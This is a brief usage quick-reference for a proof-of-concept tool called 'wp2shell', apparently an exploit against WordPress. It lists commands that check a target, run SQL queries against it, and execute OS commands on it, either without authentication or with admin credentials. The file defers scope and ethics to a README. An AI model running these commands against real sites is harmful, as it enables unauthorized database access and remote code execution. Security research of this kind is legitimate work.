# wp2shell-poc — syntax quickref

Priv: 🔵 unauth · See `README.md` for scope + ethics; this file is syntax only.

```sh
cd "$(dirname "$0")" && source .venv/bin/activate
python wp2shell.py --help               # subcommands + flags
python wp2shell.py check --target URL
python wp2shell.py read  --target URL --query "SELECT 1"
python wp2shell.py shell --target URL --cmd 'id'
python wp2shell.py shell --target URL -u ADMIN -p PASS --cmd 'id'   # cred mode
```
